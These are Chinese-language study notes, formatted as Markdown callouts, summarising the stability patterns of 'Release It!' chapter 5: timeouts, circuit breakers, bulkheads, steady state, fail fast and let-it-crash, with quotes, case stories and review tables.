> 他曾经做过一个项目：把 **BSD sockets 库移植到大型机上的 UNIX 环境**。整个项目中两件事令他困扰：①满眼的 `#ifdef` 让它看起来不像一个可移植操作系统，而像**二十个不同操作系统绞在一起**；②**网络代码里绝对充斥着针对不同「口味」超时的错误处理**。
> **项目结束时，他终于理解并欣赏了超时的意义。**

> [!note] 超时的核心价值：**故障隔离（fault isolation）**
> **Well-placed timeouts provide fault isolation —— 别的服务或设备里的问题不必变成你的问题。**

> [!warning] 三个残酷现实
> 1. **抽象层次越高，超时放置越差。** 有些高层 API **几乎没有显式超时设置**。
> > “ Presumably the designers behind these APIs have never been awakened in the wee hours to recover a crashed system. ”
> 2. 很多 API 同时提供带超时的调用和一个更简单、更容易、**永远阻塞**的调用。
> > **“It would be better if… the no-timeout version were labeled ‘CheckoutAndMaybeKillMySystem.’”**
> 3. **商业软件的客户端库出了名地缺乏超时。** 它们常常代你的系统直接做 socket 调用 —— **通过把 socket 从你的代码里藏起来，它们也就阻止了你设置至关重要的超时。**

> [!tip] 超时必须覆盖的四层（务必逐条对照自己的系统）
> | 层 | 要求 |
> |---|---|
> | **集成点（outbound）** | 连接超时 + 读超时，缺一不可 |
> | **资源池** | **任何会阻塞线程的资源池都必须有超时**，以保证调用线程最终会解除阻塞 —— **不管资源有没有变得可用** |
> | **语言级同步/mutex** | **始终使用带超时参数的那个版本** |
> | **贴 retry 的场景** | 见下方「重试原则」 |

> [!note] 工程实践：把长操作收敛成可复用原语
> 典型交互：从资源池检出数据库连接 → 跑查询 → 把结果集变成对象 → 把连接还回池里。**这中间至少有三个点可能无限期挂起。**
> 不要把这个序列（连同所有超时处理）在几十个地方各写一遍，而是：
> - 创建一个 **query object**（见 *Patterns of Enterprise Application Architecture* [Fow03]）来表示**其中会变的那部分**；
> - 用一个 **generic gateway** 提供**连接处理、错误处理、查询执行、结果处理**的模板 —— **你只需要在一个地方把它做对**，调用代码只需提供核心逻辑；
> - **把这个共同的交互模式收敛到一个类里，也让应用**断路器**变得容易得多。**
> - **充分利用你的平台**：像 **Amazon API Gateway** 这样的基础设施服务能替你处理大量脏活；使用回调或响应式风格的语言运行时也让你更容易指定超时。

> [!question] “Is All This Clutter Really Necessary?”（p92 边栏）—— 值得这么麻烦吗？
> 确实会大幅增加复杂度，**你可能会发现有一半的代码是在做错误处理而不是提供功能。**
> **作者的回答：**
> > “ **the essence of aiming for production — instead of aiming for QA — is handling the slings and arrows of outrageous fortune.** ”
> > （**瞄准生产、而不是瞄准 QA，其本质就是要接住命运那恶意的弓箭。**）
> **写得好的错误处理代码会增加韧性。你的用户不会为此感谢你 —— 因为没有人会注意到一个系统「没有宕机」 —— 但你晚上会睡得更好。**

> [!warning] 重试原则（很多人踩坑）
> - “best effort” 哲学下人们会在超时后立即重试。**立即重试的后果有好有坏 —— 若这次失败源于某个实质性问题，那么立即重试很可能再失败一次。**
> - **某些瞬时故障可以靠重试克服（例如 WAN 上丢包）；但在数据中心内部，故障大概率是「连接另一端有毛病」。** 作者的经验：**网络问题或其他服务器的问题往往持续一段时间** —— 因此**快速重试极可能再次失败。**
> - **从调用方的视角，“让我等更久”是非常糟糕的事。** 如果因为超时无法完成操作，**更好的做法是先返回一个结果** —— 可以是失败、成功，或者“我已把工作排队稍后执行”的说明（如果我应该在乎这个区别的话）。**总之，先带着答案回来。** 让我等着你重试，**可能把你的响应时间推过我的超时阈值**，而且肯定让我白占资源更久。
>
> ✅ **正确做法：把工作排队、稍后慢速重试。** 类比邮件系统的 store-and-forward：
> > “ **想象一下，如果为了让邮件送达，发送方与接收方之间的每一台邮件服务器都必须在线、准备好处理你的邮件、并且必须在 60 秒内响应 —— 那么全球邮件系统能扩展到什么程度？** ”
> > **queue-and-retry 保证：一旦远端服务器恢复健康，整体系统就会自行恢复。** 工作不必仅仅因为大系统的某一部分失灵就彻底丢失。
>
> **多快算够快？** 对一个位于 Web API 后面的服务，**“fast enough” 大概是 10–100 毫秒**；超过这个范围，**你开始损失容量和客户。**

> [!note] 与其他模式的关系
> - **与**断路器**天然协同**：**断路器可以把超时计数起来，当超时太多时就跳闸（trip）到 “off” 状态。**
> - **与 Fail Fast 的区别（必背）**：两者都处理延迟问题，但
>   - **Timeouts：当你需要保护自己的系统免受别人的失效时使用 → 主要作用于出站请求（outbound）；**
>   - **Fail Fast：当你需要报告为什么自己无法处理某笔事务时使用 → 作用于入站请求（incoming）。**
>   - **“They’re two sides of the same coin.”**
> - 对**无限结果集**：**超时也能帮上一点**（阻止客户端处理完整结果集），**但不是最有效的办法，只能算权宜之计（stopgap）。**
> - **超时适用于一大类通用问题，因此它帮助系统从「未预料到的事件」中恢复。**

> [!tip] Remember This（三条）
> 1. **Apply Timeouts to Integration Points, Blocked Threads, and Slow Responses.** —— 超时阻止对集成点的调用变成阻塞线程，**从而避免级联失效**。
> 2. **Apply Timeouts to recover from unexpected failures.** —— 当一个操作耗时过久，**有时我们并不在乎为什么 —— 我们只需要放弃并继续前进。**
> 3. **Consider delayed retries.** —— 大多数导致超时的原因短时间内不会解决；立即重试很可能撞上同样的问题再超时一次，**只是让用户为了她的错误消息等得更久。大多数时候，你应该把操作排队后重试。**

---

#### 5.2 Circuit Breaker（p95）

> [!abstract] 一句话
> **让电流通过一个阻抗会产生热量，热量正比于「电流的平方 × 电阻」（$I^2R$）。** 房子没有超导布线，于是电器之间这种**隐藏耦合**让墙里的线发热，有时热到起火。Whoosh，房子没了。

> [!note] 历史三步曲（理解设计意图）
> | 阶段 | 机制 | 缺点 |
> |---|---|
> | ① 无保护 | 插太多电器 → 墙线发热起火 | — |
> | ② 保险丝（fuse） | **“The entire purpose of an electrical fuse is to burn up before the house does. It’s a component designed to fail first, thereby controlling the overall failure mode.”** —— 一个**专门被设计成首先失效**的部件，从而**控制整体的失效模式** | ①一次性 → **可能用完**；②美国家用保险丝直径和铜便士差不多 → **人们用 3/4 英寸铜片自制替代品**。Whoosh，房子又没了 |
> | ③ 断路器 | **detect excess usage, fail first, and open the circuit** | 可复位 → **危险过去后，断路器可以被复位以恢复系统完整功能** |
>
> **更抽象地说：断路器让一个子系统（电路）得以失效（过流，可能来自短路）而不至于摧毁整个系统（房子）。**

> [!warning] 软件版本的关键定义
> 用**一个组件包裹危险操作，使得系统不健康时它可以绕开（circumvent）这些调用**。
> **这与重试不同：断路器是为了阻止操作，而不是重新执行操作。**

##### 5.2.1 三态转换（p95–96）

> [!info] 建议复习原书图表：第 96 页 - 图 5-1 断路器状态图
> 一句话概括：Closed（正常放行；失败计数）→ 失败数/失败频率超过阈值 → Open（调用立即失败，不执行真实操作）→ 经过一段合适的时间（attempt reset）→ Half-Open（放行**一个**试探调用；成功则复位到 Closed，失败则回到 Open）。
> **核心结论：断路器的价值是「先停止调用」，而非「重试」——它把“系统是否已坏”的判断做成了状态机，从而给下游争取恢复的时间。**

| 状态 | on call 行为 | 转换条件 |
|---|---|---|
| **Closed（闭合）** | **pass through**，正常执行操作（可以是对外的调用，也可以是受超时或其他执行失败影响的**内部操作**）。成功 → **reset count**；失败 → **count failure** | 失败数（更精细的实现里是**失败频率**）达到阈值 → trip breaker |
| **Open（断开）** | **fail immediately**，完全不尝试执行真实操作 | 经过一定时间（reset timeout）→ attempt reset → Half-Open |
| **Half-Open（半开）** | 放行**下一次调用**去执行危险操作 | 成功 → **reset** 回 Closed；失败 → **trip breaker** 回 Open，等待下一个超时周期 |

> [!note] 实现要点（参数维度）
> 1. **失败类型可以分别统计、分别设阈值** —— 例如对 “**timeout calling remote system**” 设比 “**connection refused**” **更低的阈值**。
> 2. **Open 时对进来调用怎么办？**
>    - 最简单：**立即失败**，最好抛一个**区别于普通超时异常的异常**，以便调用方能给出有用的反馈；
>    - **fallback 策略**：返回**上一个好响应**或**缓存值**；返回**通用答案**而不是个性化答案；甚至在首选服务不可用时**调用备用（secondary）服务**。
> 3. **“多少失败算太多？” —— 要用「密度」而不是「总数」。**
> > “ There’s a world of difference between observing **five faults spread evenly over five hours** versus **five faults in the last thirty seconds**. We’re usually more interested in the **fault density** than the total count. ”
> > 作者推荐 **Leaky Bucket 模式**（*Pattern Languages of Program Design 2* [VCK96]）：一个简单计数器，每次观测到 fault 就 +1；**后台有一个线程或定时器周期性把它减 1（减到 0 为止）**。若计数超过阈值，就说明 fault 正在快速涌入。
> 4. **作用域必须是「单个进程」。**
> > “ A circuit breaker should be built at the **scope of a single process**. ” —— 同一个状态影响进程内的每个线程，但**不跨进程共享**。代价是多个实例会各自独立地“发现”提供方挂了（效率略低）；**但共享断路器状态会引入又一次进程外通信 —— 那意味着安全机制本身引入了一种新的失效模式！**
> 5. **即便只在进程内共享，断路器也难逃多线程编程的各种恐怖。** ⚠️ **务必避免不小心把所有对远端系统的调用都串行化成单线程！** —— **每个语言和框架都有开源断路器库，最好从现成的开始。**

> [!warning] 断路器是「自动降级」，因此必须与业务方一起决定降级策略
> **断路器的本质是：系统在压力下自动降级功能。** 无论 fallback 是什么，它都可能影响业务 → **决定 Open 时如何处理调用，必须让系统的 stakeholders 参与进来。**
> > **“零售系统在无法确认用户商品可否供货时，还应该接单吗？如果无法验证信用卡或收货地址呢？”**
> > 当然，这类对话并非断路器独有 —— **但讨论断路器往往比索要一份需求文档更能有效地开启这个话题。**

> [!tip] 运维视角（Ops 也是 stakeholder）
> - **断路器状态的任何变化都必须记录在日志里；当前状态必须能被查询和监控暴露出来。**
> - ⭐ **状态变化的频率本身就是一个值得长期画图的指标 —— 它是企业别处存在问题的领先指标（leading indicator）。**
> - **运维必须有办法手动 trip 或 reset 断路器。**
> - **断路器也是采集「调用量」与「响应时间」指标的方便之处。**

> [!note] Remember This（三条）
> 1. **Don’t do it if it hurts.** —— **断路器是保护你的系统免受各类集成点问题的基本模式。集成点一有难，就停止调用它！**
> 2. **Use together with Timeouts.** —— **断路器擅长在集成点有问题时避免调用；超时则负责表明集成点有问题。**
> 3. **Expose, track, and report state changes.** —— **断路器跳闸永远意味着出现了异常。它必须对运维可见，必须被上报、被记录、被趋势化、被关联分析。**

> [!question] 自测
> 为什么作者说断路器不能跨进程共享？（答案：共享状态会引入新的进程外通信，安全机制本身会引入新的失效模式。）

---

#### 5.3 Bulkheads（p98）

> [!abstract] 一句话
> **船上的隔板（bulkhead）把船分成独立的水密舱室。** 舱门关闭时，隔板阻止水从一个舱流向另一个舱 —— **船体的一次破损不会不可挽回地让船沉没。隔板强制执行的是「损害遏制」原则。**
> **你也可以用同样的手法：通过分区，让系统一部分的失效不至于毁掉一切。**

> [!note] 四种粒度（从小到大）
> | 粒度 | 做法 | 备注/限制 |
> |---|---|
> | **线程组（进程内）** | 在函数/职能之间划分**独立的线程组** | 例：**为管理用途预留一小池请求处理线程** —— 即便应用服务器上所有请求处理线程都挂住了，**它仍能响应管理请求**（比如用于**采集复盘数据**，或**执行关机指令**） |
> | **进程绑定（CPU 亲和）** | 把进程绑定到某个或某组 core，OS 只在这些 core 上调度它的线程 | 常被视为**性能调优**（减少进程在 core 间迁移造成的 **cache bashing**）；但作为**舱壁**：**一个进程发狂通常会拖垮整台主机 —— 作者见过一台八核服务器被单个进程吃掉。若该进程绑定到一个 core，它最多只能吃掉那个 core 的所有周期** |
> | **服务器/虚拟机** | **物理冗余是最常见的隔板形式**：4 台独立服务器，一台硬件坏不影响其他；一台服务器上的两个应用实例同理（除非外部因素同时影响两者） | ⚠️ **冗余虚拟机不如冗余物理机结实 —— 多数 VM 供给工具不允许你强制物理隔离，因此多个 VM 可能落在同一台物理机上** |
> | **服务分区 / 服务器农场** | 关键服务实现为**若干独立农场**，某些预留给关键应用，另一些供非关键用途 | 见下方 ATG 票务案例 |

> [!info] 建议复习原书图表：第 99–100 页 - 图 5-2 / 5-3（Baz 共享 → Baz Pool 1 / Pool 2）
> 一句话概括：Foo 和 Bar 都依赖企业服务 Baz → 互相暴露在对方的风险里；把 Baz 拆成两个 pool、各自 dedicated 给一个关键客户端后，**大部分隐藏链接被消除**（尽管它们可能仍共享数据库，从而产生跨实例死锁 —— 那是另一个反模式）。
> **核心结论：共担 VERSUS 独占。为一个共享服务分区，能把「不可见的耦合」变成可见的、可控的容量承诺。**

> [!note] 真实案例式推理（呼应 Ch2）
> **票务系统可以为「客户值机」提供专用服务器** —— 这样即使其他共享服务器被（坏天气时常见的）“航班状态”查询压垮，值机也不受影响。
> **这样的分区本可以让 Ch2 那家航空公司继续在机场为旅客办理值机，即便渠道伙伴当天无法查询票价。**

> [!note] 云端与 FaaS
> - **在云上，应把实例跑在不同「分区」中**（例如 **AWS 的 zone 与 region**）—— 这些是**粒度很大、分割很强**的块。
> - **使用 FaaS 时，基本上每一次函数调用都运行在自己的舱室里。**

> [!warning] 云时代的升级：隔板不必是永久性的
> **有了基于云的系统与软件定义负载均衡器，bulkheads 不需要是永久的。** 借助一点自动化，**可以切出一簇 VM，并让负载均衡器把某个特定消费者的流量引到那簇机器上。**
> **这类似 A/B 测试，但目的是保护而不是实验。动态分区可以随流量模式变化而创建和销毁。**

> [!note] 如何选边界？（业务 × 架构的交叉分析）
> **最好当然是保留全部能力；但在假定失效会发生的前提下，你必须考虑如何把失效造成的损失降到最低。这件事不容易，也没有放之四海的规则。**
> 做法：**审视每一次能力丧失对业务的影响，并把这些影响与系统架构交叉对照。** 目标是找出**天然边界**，使得划分既**技术可行**又**财务有益**。
> **这些边界可以按「调用方」对齐、按「功能」对齐，或按「系统拓扑」对齐。**

> [!note] 有效性
> **隔板在失效面前仍维持服务（或部分服务）方面很有效。它在 SOA 里尤其有用 —— 在那里单个服务的失效会在整个企业产生回响。实际上，SOA 中的一个服务代表着企业的一个单点故障。**

> [!tip] Remember This（三条）
> 1. **Save part of the ship.** —— **舱壁**模式通过划分容量，在坏事发生时保留**部分功能**。
> 2. **Pick a useful granularity.** —— 可划分的是**应用内的线程池**、**服务器内的 CPU**，或**集群内的服务器**。
> 3. **Consider Bulkheads particularly with shared services models.** ——
> > **“If your service goes down because of a Chain Reaction, does the entire company come to a halt? Then you’d better put in some Bulkheads.”**

---

#### 5.4 Steady State（p101）

> [!abstract] 一句话
> **第三人版 Roget 词典对 fiddling 的定义：“To handle something idly, ignorantly, or destructively.”** 同义词：fool、meddle、tamper、tinker、monkey。
> **Fiddling 之后往往紧跟着 “ohnosecond” —— 那一瞬间你意识到自己按错了键、搞垮了一台服务器、删掉了关键数据。**
> **人类每一次触碰服务器，都是一次非受迫性失误的机会。**

> [!note] 真实事故：resilver 打错方向
> 一位工程师出于好心，发现某服务器**根盘镜像不同步**，于是执行 “resilver” 命令让两块盘重新同步。**不幸的是他打错了（typo），把「好的根盘」从刚刚换上用来替代坏盘的那块全新空盘同步了过来 —— 于是瞬间抹掉了那台服务器上的操作系统。**

> [!warning] “宠物 vs 牲畜”（pets vs cattle，早于该术语流行）
> **如果系统需要大量摇手柄（crank-turning）和人工伺候（hand-holding）才能保持运行，管理员就会养成「一直登录着」的习惯。这种情况大概说明这些服务器是 pets 而不是 cattle，并不可避免地导致 fiddling。**
> → 目标：**系统应当能在没有人干预的情况下至少跑完一个发布周期。**
> **“no fiddling” 的极端形式 = 不可变基础设施（immutable infrastructure）—— 它根本没法被 fiddle！**（见 Automated Deployments, p242）
> - 若一个季度才部署一次，“一个发布周期”要求相当高；若是从版本控制持续部署的微服务，则相当容易。
> - **除非系统每天都在崩（那就去找稳定性反模式），登录生产机最常见的原因大概就是清理日志文件或清理数据。**

> [!note] **稳态**的形式化定义（这是全书最“一句话可背”的定义之一）
> **任何会累积资源的机制（文件系统里的日志文件、数据库里的行、内存里的缓存），就像一道高中微积分题里的水桶：**
> $$\frac{dV}{dt} = r_{\text{in}} - r_{\text{out}} \quad \Rightarrow \quad \text{必须有 } r_{\text{out}} \ge r_{\text{in}} \text{，否则桶终将溢出}$$
> **桶满了之后坏事就来了：服务器宕机、数据库变慢或报错、响应时间一飞冲天。**
> > **Steady State 模式：对于每一个累积资源的机制，必须有另一个机制去回收那个资源。**

##### 5.4.1 Data Purging（p102）

> [!note] 为什么总是被砍掉
> 计算资源永远有限，**因此不可能无限制地持续增加消耗。** 但在发布「新杀手级应用」的兴奋里，**数据清理总是拿到最短的那根签** ——
> > “ **It certainly doesn’t demo as well as…well, anything demos better than purging, really.** ”
> > （它当然没法演示得那么好看 —— **其实，什么都比清理演示起来更好看。**）

> [!warning] 数据增长的两个可观测信号（用于预警）
> 1. **数据库服务器上 steadily increasing I/O rates（持续上升的 I/O 速率）**；
> 2. **在恒定负载下 latency 上升（increasing latency at constant loads）。**
> > 作者的拟人化比喻：**“总有一天，你的小数据库会长大的。当它进入青春期 —— 大约是人类两岁时 —— 它会变得阴晴不定、闷闷不乐、充满怨恨。”** 最坏的情况下，它会开始削弱整个系统。

> [!note] 为什么难做（两半难题）
> | 一半 | 内容 |
> |---|---|
> | **关系完整性约束** | 很难干净地移除过期数据而不**留下孤儿行** |
> | **数据删掉之后应用还能不能跑** | 这需要**写代码 + 做测试** |
>
> **少有通用规则**：RDBMS + ORM 对**悬空引用**处理得很糟，而**文档型数据库甚至都不会注意到。**

> [!warning] 经典的自欺欺人
> **“我们上线后有六个月来实现清理。”**（作者吐槽：**“不知为何，他们永远都说‘六个月’。这有点像程序员估工期的‘两周’。”**）
> **现实**：上线之后总会有紧急发布去修严重缺陷、加营销部不想再等的 “must-have” 功能 —— **头六个月转瞬即逝。而第一个版本上线那天，引信就被点燃了。**

##### 5.4.2 Log Files（p103）

> [!note] 一句俏皮话
> **“One log file is like one pile of cow dung — not very valuable, and you’d rather not dig through it. Collect tons of cow dung and it becomes ‘fertilizer.’”**
> （一个日志文件像一坨牛粪：没多大价值，你也不想去翻。但**收集成吨的牛粪，它就变成了“肥料”**。）

> [!warning] 磁盘满的时机：远早于你以为的 100%
> **UNIX 系统会把最后 5–10%（取决于文件系统配置）的空间保留给 root** —— 这意味着**应用在文件系统用到 90% 或 95% 时就会开始收到 I/O 错误**。
> - **当然，如果应用以 root 身份运行，它可以吃掉最后一个字节。**
> - **Windows 系统上，应用永远可以用到最后一个字节。**
> - 无论哪种，**操作系统都会把错误报回应用。**

> [!note] 后果从轻到重
> 1. 最好：日志文件系统与关键数据存储分离，且应用代码自我保护得好 → 用户毫无察觉；
> 2. 尚可：一条措辞得体的错误提示，请用户稍候再来；
> 3. 再下几级：把 **stack trace 直接甩给用户**；
> 4. **最糟（真实案例）**：某系统开发者在 servlet pipeline 里加了一个 **“universal exception handler”**，它会记录任何类型的异常。**它是可重入的 —— 如果在记录异常的过程中又发生异常，它会把「原异常」和「新异常」都记录下来。** 一旦文件系统满了，**这个可怜的处理器就疯了，试图记录一摞越堆越高的异常。因为有多线程，每个线程都在记录各自的西西弗斯式异常 —— 这台应用服务器吃掉了整整八个 CPU**（虽然只吃了一会儿）。**这些异常又像斐波那契的兔子一样成倍繁殖，迅速耗尽所有可用内存 —— 紧接着就是崩溃。**

> [!tip] 实操
> **配置日志轮转只需要几分钟。**
> - UNIX：对遗留代码、第三方代码、或没用主流日志框架的代码，**`logrotate` 工具无处不在**；
> - Windows：可以在 **Cygwin 下编译 logrotate**，或者手写一个 **.vbs / .bat 脚本**。
> > **“Logging can be a wonderful aid to transparency. Make sure that all log files will get rotated out and eventually purged, though, or you’ll eventually spend time fixing the tool that’s supposed to help you fix the system.”**

##### 5.4.3 合规与日志留存（p104 边栏）

> [!note] 别被「合规要永久保留」带偏
> 各种合规要求确实要求**留存日志若干年**：**SOX（Sarbanes–Oxley Act of 2002）** 要求对任何产生财务重大影响的系统有充分控制 —— 公司必须能证明没人能动过财务数据；另一个常见要求是**记录并证明只有授权用户访问了特定数据**；此外还有行业与国别法规。
> ⚠️ **但：单台机器不可能留存那么久的日志 —— 大多数机器都活不了那么久，尤其是你在云上的时候！**
> **最佳做法：尽快把日志从生产机挪走，存到一个集中式服务器上，并密切监控它是否被篡改。**
> 补充：**生产系统上的日志文件信噪比极差。应尽快把日志从各主机运走 —— 传送到一个集中式日志服务器（如 Logstash），在那里被索引、搜索和监控。**

##### 5.4.4 In-Memory Caching（p105）

> [!note] 一句话
> **对一台长期运行的服务器来说，内存就像氧气。无人看管的缓存会吸光所有氧气。**
> **低内存状况同时威胁稳定性与容量。因此构建任何缓存都要问两个问题：**
> 1. **可能 key 的空间是有限的还是无限的？（Is the space of possible keys finite or infinite?）**
> 2. **被缓存的条目会不会变化？（Do the cached items ever change?）**

> [!tip] 规则
> **如果可能 key 的数量没有上界，就必须强制执行缓存大小限制，并且缓存需要某种失效机制。**
> - **最简单的机制是基于时间的缓存清空（time-based cache flush）。**
> - 也可以研究 **LRU（least recently used）** 或 **working-set 算法**，但 ——
> > **“nine times out of ten, a periodic flush will do.”（十次有九次，周期性 flush 就够了。）**

> [!warning] 恶性循环
> **缓存使用不当是内存泄漏的主要成因**，进而导致**每天重启服务器**这类恐怖事件。
> **没有什么比每天（或每晚）例行公事更能让管理员养成登录生产系统的习惯了。**

> [!note] 收效
> **Sludge（污泥）堆积是慢响应的主要成因，因此**稳态**有助于避开那个反模式；**稳态**还通过减少对运维登录生产服务器的需求，促成更好的运维纪律。**

> [!tip] Remember This（四条）
> 1. **Avoid fiddling.** —— 消除重复的人工干预需求。**你的系统应当能在没有一个典型部署周期所需的手动磁盘清理或夜间重启的情况下运行。**
> 2. **Purge data with application logic.** —— **DBA 可以写脚本清数据，但他们不一定知道数据被删掉后应用会怎么表现。维护逻辑完整性（尤其在用 ORM 工具时）要求由应用自己来清理它的数据。**
> 3. **Limit caching.** —— “**In-memory caching speeds up applications, until it slows them down.**”
> 4. **Roll the logs.** —— **不要无限期保留日志文件。按大小配置日志轮转。如果为了合规需要留存，请在非生产服务器上做。**

---

#### 5.5 Fail Fast（p106）

> [!abstract] 一句话
> **如果慢响应比没有响应更糟，那么最糟的一定是「慢的失败响应」。**
> 就像在 DMV（车管所）排了冗长的队，结果被告知「你要填另一张表，请回去队尾重排」。
> > **“Can there be any bigger waste of system resources than burning cycles and clock time only to throw away the result?”**

> [!note] 怎么判断“会失败”？（不需要 Deep Learning，不需要数据科学家团队）
> 存在一大类 **“resource unavailable” 失效**：
> | 场景 | Fail Fast 的做法 |
> |---|---|
> | **负载均衡器** | 收到连接请求但服务池中**没有一台服务器在工作** → **应当立即拒绝连接**。⚠️ **有些配置会让 LB 把连接请求排队一会儿，期待服务器很快可用 —— 这违反了 Fail Fast 模式。** |
> | **服务自身** | 从入站请求就能大致推断需要哪些数据库连接与外部集成点 → **先把需要的连接快速检出、先检查相关断路器的状态**。这是**厨师的 mise en place（备料）**的软件等价物 —— **在开工之前把原料备齐。任何资源不可用就立即失败，而不是干到一半才发现。** |
> | **Web 应用** | **在 servlet 或 controller 里、在碰数据库之前做基础参数校验。** —— 这是把一部分参数校验从领域对象挪到 “Query object” 里的好理由。 |

> [!tip] 真实案例：“We Got the Fax—It’s All Black”（p107）
> 项目背景：为一家**影楼公司**做高分辨率印刷的图像渲染软件。
> **上一代软件的问题**：如果 **color profiles / images / backgrounds / alpha masks 缺失，它会“渲染”出一张全零像素的黑图**。这张黑图进入印刷流水线被印出来 —— **浪费纸张、化学药剂和时间**。质检人员挑出黑图，退回流程起点做诊断调试修复（**通常是把开发者叫到印刷厂**），最后重做这张废图。**由于订单本来就已经迟了，他们会插队加急重做 —— 这意味着它打断了流水线、直接排到队首。**
>
> **新渲染器应用 Fail Fast**：
> - 打印任务一到，就立刻检查**每一种字体**（缺字体会造成类似重做，但不是黑图）、**每一张图片、背景、alpha mask** 是否存在；
> - **预先分配内存**，这样它不会在后面因分配失败而崩；
> - **在任何失败发生时立即上报给作业控制系统 —— 在浪费几分钟计算时间之前**；
> - 最好的是：**“坏”订单会被直接从流水线里拉出来**，避免了半成品订单卡在流程末端等待。
> - **成果：新渲染器上线后，由软件导致的重做率降到零。** 订单仍可能因质量问题重做（镜头进灰、曝光不佳、裁切糟糕）—— **但至少不是我们的软件造成的。**
>
> ⚠️ **唯一没预分配的是最终图像的磁盘空间** —— 他们**在客户的指示下**违反了**稳态**，客户声称自己有一套坚如磐石的清理流程。**事实证明，那套“清理流程”就是一个人偶尔手工删一批文件。上线不到一年，磁盘就满了。**
> > **唯一破坏 Fail Fast 原则的地方，正是渲染器唯一一处「在浪费了力气之后才报错」的地方：它会渲染图像（几分钟计算时间），然后才抛异常。**

> [!warning] 失败的两种语义必须区分
> **Even when failing fast, be sure to report a system failure (resources not available) differently than an application failure (parameter violations or invalid state).**
> **如果笼统地报 "error"，可能导致上游系统因为「某个用户输入了错数据并按了三四次 Reload」就跳闸了一个断路器。**

> [!note] 收益
> Fail Fast 通过避免慢响应提升整体稳定性。**与超时一起，快速失败有助于阻止迫在眉睫的级联失效；它也有助于在系统因部分失效而受压时维持容量。**

> [!tip] Remember This（三条）
> 1. **Avoid Slow Responses and Fail Fast.** —— **inform callers quickly. 别让他们等着错误消息，也别让他们等到自己超时 —— 那只是把你的问题变成他们的问题。**
> 2. **Reserve resources, verify Integration Points early.** —— 务必在开始之前确认自己能完成这笔事务。**若关键资源不可用（例如某个必需外部调用上的断路器已跳闸），就不要浪费工作干到那一步 —— 从事务开始到中间这段时间里情况发生变化的概率极小。**
> 3. **Use for input validation.** —— **基本的用户输入校验要做得比保留资源还早。不要先检出数据库连接、取领域对象、填充它们、再调用 `validate()`，最后才发现一个必填参数没填。**

---

#### 5.6 Let It Crash（p108）

> [!abstract] 一句话
> **有时候，为了创造「系统级稳定性」，你能做的最好的事就是放弃「组件级稳定性」。** Erlang 世界里这叫 **let it crash**。
> **维度在增殖，状态空间在指数爆炸 —— 没有办法测遍一切、也没有办法预判系统所有可能坏掉的方式。我们必须假定错误会发生。**
> **关键问题是：“我们拿这个错误怎么办？”**

> [!note] 论证
> 通常做法是试图恢复：用异常处理器调整执行栈、用 try-finally 或块作用域资源清理内存泄漏，把系统拉回一个**已知良好状态**。这够吗？
> > **“The cleanest state your program can ever have is right after startup.”**
> > （**你的程序所能拥有的最干净的状态，就是刚刚启动之后的那一刻。**）
> > “let it crash” 主张**错误恢复是困难且不可靠的**，所以我们的目标应该是**尽快回到那个干净的启动状态。**

> [!warning] 要让 “let it crash” 成立，四个条件缺一不可

| 条件 | 要求 | 具体数值 / 案例 |
|---|---|---|
| **① Limited Granularity（有限粒度）** | **崩溃必须有边界** —— 隔离地崩掉一个组件，系统其余部分必须自我保护接住级联失效 | Erlang/Elixir 中天然边界是 **actor**：运行时允许一个 actor 终止而不连带整个 OS 进程。其他语言有 actor 库（Java/Scala 的 **Akka**, http://akka.io）—— ⚠️ **它们把 actor 模型叠加在一个根本不知道 actor 为何物的运行时上。如果你遵守库的资源管理与状态隔离规则，仍可获得好处 —— 但要计划做更多 code review 来确保每个开发者都遵守。** 微服务架构中，**整个服务实例**可能是合适粒度（取决于替换速度） |
| **② Fast Replacement（快速替换）** | 必须能**尽快**回到干净状态；否则太多实例同时重启会造成性能下降，极限情况下**所有实例都在忙重启 → 服务损失** | **进程内组件（actor）：重启时间以「微秒」计** —— 调用方基本不会有感觉，你得专门写个测试用例才测得出。<br>**Go 二进制跑在容器里**：起一个新容器 + 进程以**毫秒**计 → **直接崩整个容器**。<br>**AWS 长驻 VM 上的 NodeJS 服务**：起 NodeJS 进程只要毫秒，但**起一台新 VM 要几分钟** → **只崩 NodeJS 进程**。<br>**数据中心 VM 上老旧的 JavaEE 应用：启动以「分钟」计 → “let it crash” 不是正确的策略。** |
| **③ Supervision（监督）** | 需要一个能准则化地管理重启的机制 | 别用 bash `while()` 脚本 —— **如果问题在重启之间持续存在，这个脚本基本就是对服务器做 fork 炸弹。** **actor 系统用「层次化的监督者树」**：actor 终止 → 运行时通知监督者 → 监督者决定**重启该子 actor / 重启它的全部子 actor / 自己也崩**；**若监督者自己崩溃，运行时会终止它的所有子 actor 并通知它的上级** —— 最终整棵树的某个分支都能以干净状态重启。**“The design of the supervision tree is integral to the system design.”**<br>★ **注意：监督者不是服务的消费者。管理工作进程 ≠ 请求工作。把两者混为一谈的系统会遭殃。**<br>★ **监督者要密切跟踪重启子进程的频率：若子重启过于密集，监督者可能需要自己也崩掉** —— 这表明要么状态没有被充分清理，要么整个系统处于危险中，而监督者只是在掩盖底层问题。<br>⚠️ **PaaS 里平台自己决定是否拉起替代实例，虚拟化 + autoscaling 里由 autoscaler 决定 —— 但它们都不是监督者，因为它们缺乏「酌情权」：即使马上会再崩，它们也一定会重启；而且没有层次化监督的概念。** |
| **④ Reintegration（重新整合）** | 崩溃并重启之后，**系统必须恢复调用那个新恢复的提供方** | 若实例是被直接调用的 → **调用方应有断路器来自动重新整合该实例**。若是负载均衡池的一部分 → **实例必须能重新加入池接受工作**：PaaS 会替容器搞定；**数据中心里静态分配的 VM，则应在负载均衡器的健康检查开始通过时被重新纳入。** |

> [!tip] Remember This（四条）
> 1. **Crash components to save systems.** —— **通过组件级的不稳定来创造系统级的稳定，看起来违反直觉；即便如此，它可能是回到已知良好状态的最好办法。**
> 2. **Restart fast and reintegrate.** —— **“崩得好”的关键是快速起来**；否则太多组件 bouncing 时有服务损失风险。**组件一旦起来就应被自动重新整合。**
> 3. **Isolate components to crash independently.** —— **用断路器隔离调用方；用监督者决定重启的范围；设计监督树使崩溃被隔离、不影响无关功能。**
> 4. **Don’t crash monoliths.** —— **带有重型运行时或漫长启动过程的大进程不适合应用此模式；把很多功能耦合进单个进程的应用同样是糟糕选择。**

---

#### 5.7 Handshaking（p111）

> [!abstract] 一句话
> **握手 = 设备之间用来调节通信的信号。** 串行协议（如 **EIA-232C**，即旧称 RS-232）依赖接收方指示自己何时准备好收数据；**模拟调制解调器**用握手协商速率与信号编码；**TCP 用三次握手（p37）建立 socket 连接**，并且允许接收方信号通知发送方停止发送直到自己准备好。
